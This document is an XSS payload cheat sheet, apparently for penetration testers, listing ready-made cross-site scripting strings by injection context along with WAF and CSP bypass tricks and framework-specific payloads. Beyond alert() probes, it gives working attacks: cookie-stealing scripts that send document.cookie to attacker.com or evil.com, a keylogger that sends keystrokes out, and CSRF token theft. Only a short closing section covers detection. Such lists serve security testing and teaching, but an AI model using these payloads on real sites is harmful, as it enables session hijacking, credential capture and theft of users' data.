# ⚡ XSS Payloads — Cross-Site Scripting Arsenal

Organized from basic detection through WAF bypass to framework-specific exploitation. Each payload explains WHY it works — understanding the parser behavior matters more than memorizing strings.

## Basic (Start Here)

1. **Event handler on common tags** — `<img src=x onerror=alert(1)>` — Works because `onerror` fires when the image source fails. No user interaction needed. The simplest reflected XSS test.

2. **SVG with onload** — `<svg onload=alert(1)>` — SVG is often allowed in sanitizers that block `<script>`. `onload` fires immediately when the SVG element is parsed.

3. **Body onload via tag injection** — `<body onload=alert(1)>` — If you can inject at the start of `<body>`, this fires automatically. Useful when script tags are stripped but event handlers aren't.

4. **Input with autofocus+onfocus** — `<input autofocus onfocus=alert(1)>` — `autofocus` triggers `onfocus` without any user click. Bypasses filters looking for `onclick` or `onmouseover`.

5. **Details/summary auto-trigger** — `<details open ontoggle=alert(1)>` — HTML5 element with `open` attribute fires `ontoggle` automatically. Lesser-known tag often not in blocklists.

6. **Anchor with javascript: protocol** — `<a href="javascript:alert(1)">click</a>` — Requires user click but bypasses filters that only look for `<script>` or event handlers. Test URL/href injection points.

7. **Template literal injection** — If injecting inside JavaScript: `` ${alert(1)} `` within template strings. Also `'-alert(1)-'` to break out of string context.

## WAF Bypass

1. **Case variation** — `<ScRiPt>alert(1)</sCrIpT>` — Many regex WAFs use case-sensitive patterns. HTML parsing is case-insensitive, so mixed case bypasses string matching.

2. **Null bytes and whitespace** — `<scr\x00ipt>` or `<img/src=x onerror=alert(1)>` (forward slash as space). Null bytes terminate WAF regex matching but browsers ignore them. Forward slash is treated as whitespace in HTML tags.

3. **HTML encoding in attributes** — `<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>` — Browsers decode HTML entities inside attribute values. WAF sees encoded text, browser sees `alert(1)`.

4. **Double encoding** — `%253Cscript%253E` — If the app URL-decodes twice (proxy + backend), the WAF only sees the first layer. Second decode produces `<script>`.

5. **Tag obscuring with newlines** — `<img%0asrc=x%0aonerror=alert(1)>` — URL-encoded newlines (%0a) or tabs (%09) inside tags. Browsers treat them as whitespace, WAFs may not parse across newlines.

6. **JavaScript without parentheses** — `` onerror=alert`1` `` — Tagged template literals call functions without parentheses. Bypasses WAFs filtering for `alert(` pattern. Also: `onerror=location='javascript:alert(1)'`

7. **SVG/foreignObject nesting** — `<svg><foreignObject><body onload=alert(1)>` — Nesting HTML inside SVG via foreignObject re-enters HTML parsing context. Many sanitizers don't handle this transition.

8. **Event handlers on uncommon elements** — `<marquee onstart=alert(1)>`, `<video><source onerror=alert(1)>`, `<audio src=x onerror=alert(1)>` — WAFs block common tags but miss lesser-known HTML5 elements with event handlers.

## Advanced

1. **DOM Clobbering** — `<form id="x"><input name="y" value="javascript:alert(1)">` — Overwrites `document.x.y` DOM property. If JS code reads `document.x.y` and uses it in a sink (innerHTML, location), XSS triggers without any event handlers.

2. **Mutation XSS (mXSS)** — `<noscript><p title="</noscript><img src=x onerror=alert(1)>">` — Sanitizer parses differently than browser. DOMPurify historically vulnerable to mXSS via noscript, template, and table parsing differences.

3. **Prototype pollution to XSS** — If `Object.prototype.innerHTML` or similar can be polluted via `__proto__[innerHTML]=<img src=x onerror=alert(1)>` in query params (Lodash merge, jQuery extend), any code reading the polluted property triggers XSS.

4. **CSP bypass via JSONP** — If CSP allows `*.googleapis.com`: use `<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)">`. JSONP endpoints on allowed domains execute arbitrary callbacks.

5. **CSP bypass via base tag** — `<base href="https://evil.com/">` — If CSP has `script-src 'self'`, injecting `<base>` changes the base URL. Relative script paths now load from attacker's server.

6. **Angular template injection** — `{{constructor.constructor('return alert(1)')()}}` — In AngularJS apps (1.x), expressions in `{{}}` are evaluated. Modern Angular (2+): look for `[innerHTML]` bindings with unsanitized input.

7. **React dangerouslySetInnerHTML** — Look for `dangerouslySetInnerHTML={{__html: userInput}}`. React escapes by default, but this prop explicitly bypasses it. Also: `javascript:` in `href` props on `<a>` tags.

8. **Vue v-html directive** — `<div v-html="userInput">` renders raw HTML. Vue's template compiler also evaluates expressions: `{{this.$el.ownerDocument.defaultView.alert(1)}}` in older versions.



## Scenario-Based Payloads

### Scenario 1: Reflected in HTML Body (No Context)
```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
<body onload=alert(1)>
```

### Scenario 2: Reflected in HTML Attribute
```html
"><img src=x onerror=alert(1)>
"><svg onload=alert(1)>
"><input autofocus onfocus=alert(1)>
' onfocus=alert(1) ' autofocus='
" autofocus onfocus=alert(1) x="
```

### Scenario 3: Reflected Inside `<script>` Block
```javascript
</script><script>alert(1)</script>
';alert(1)//
';alert(1);'
';alert(1)//
</scr<script>ipt>alert(1)</script>  <!-- nested script bypass -->
```

### Scenario 4: Reflected in JavaScript String Variable
```javascript
'-alert(1)-'
'/-alert(1)-/'
'};alert(1);//
'};alert(1);function x(){'
'};location='http://evil.com/?c='+document.cookie;//
```

### Scenario 5: Reflected in JSON/API Response
```json
"-alert(1)-"
"}];alert(1)//
{"a":1}&callback=alert(1)
```

### Scenario 6: WAF Bypass (Cloudflare-Specific)
```html
<a/href="javascript:alert(1)">click</a>
<svg/onload=alert(1)>
<details/open/ontoggle=alert(1)>
<embed/src=//xss.ht/%00.swf>
<style/onload=alert(1)>
<video><source onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

### Scenario 7: DOM-Based XSS via URL Fragment
```javascript
// If page reads location.hash or location.search
// Test with URL:
https://target.com/page#<img src=x onerror=alert(1)>
https://target.com/page#<svg onload=alert(1)>
https://target.com/page?q=<img src=x onerror=alert(1)>

// If page uses innerHTML with hash:
https://target.com/page#<img src=x onerror=alert(1)>

// If page uses eval() with hash:
https://target.com/page#alert(1)
```

### Scenario 8: Angular/Vue/React Framework-Specific
```
AngularJS 1.x: {{constructor.constructor('alert(1)')()}}
AngularJS 1.x sandbox escape: {{a='constructor';b='a';c='constructor';d='alert(1)';e='x'}[a][b][c](d)(e)}}
Vue 2.x: {{this.constructor.constructor('alert(1)')()}}
React JSX: Check dangerouslySetInnerHTML={{__html: userInput}}
React href: <a href="javascript:alert(1)">click</a>
```

### Scenario 9: Cookie Theft Payload
```html
<img src=x onerror="this.src='https://attacker.com/steal?c='+document.cookie">
<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>
<script>new Image().src='https://attacker.com/steal?c='+encodeURIComponent(document.cookie)</script>
<script>navigator.sendBeacon('https://attacker.com/steal', document.cookie)</script>
```

### Scenario 10: Keylogger Payload
```html
<script>
document.addEventListener('keydown', function(e) {
    fetch('https://attacker.com/k?c=' + e.key);
});
</script>
```

### Scenario 11: CSRF Token Theft
```html
<script>
var xhr = new XMLHttpRequest();
xhr.open('GET', '/api/user', false);
xhr.send();
var csrf = xhr.responseText.match(/csrf_token[\s\S]*?value="([^"]+)"/)[1];
fetch('https://attacker.com/steal?csrf=' + csrf);
</script>
```

### Scenario 12: Blind XSS Detection
```html
<img src=x onerror="fetch('https://attacker-scanner.oastify.com/xss?c='+document.domain)">
<script>fetch('https://attacker-scanner.oastify.com/xss/'+document.domain)</script>
```

### Scenario 13: SVG Upload XSS (Full File)
```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <script>alert(1)</script>
  <rect width="100" height="100" fill="red" />
</svg>
```

### Scenario 14: JavaScript Protocol in Various Tags
```html
<a href="javascript:alert(1)">click</a>
<iframe src="javascript:alert(1)">
<object data="javascript:alert(1)">
<embed src="javascript:alert(1)">
<form action="javascript:alert(1)"><input type=submit>
```

### Scenario 15: postMessage to XSS
```javascript
// Attacker page sends malicious postMessage
window.addEventListener('message', function(e) {
    if (e.data.method === 'setAttribute') {
        document.body[e.data.method](e.data.args[0], e.data.args[1]);
    }
});

// Attacker iframe posts:
otherWindow.postMessage({
    method: 'setAttribute',
    args: ['onerror', 'alert(1)']
}, '*');
```

## Detection Signatures

- **Reflected parameter in response**: Inject `canary12345` → search response for `canary12345` → note the context (HTML body, attribute, JS string, URL)
- **Context determines payload**: Inside `<script>` → break string with `';` or `"//`. Inside attribute → break with `"` then add event handler. Inside HTML → inject new tag.
- **Check encoding behavior**: Send `<>"'&` → see what gets encoded. If `<>` encoded but `"'` aren't → attribute breakout possible.
- **DOM sources to check**: `location.hash`, `document.URL`, `document.referrer`, `window.name`, `postMessage` data — all controllable by attacker, all common DOM XSS sources.
- **Sink identification**: `innerHTML`, `document.write`, `eval`, `setTimeout(string)`, `jQuery.html()`, `.attr('href')` — where user data flows into dangerous functions.
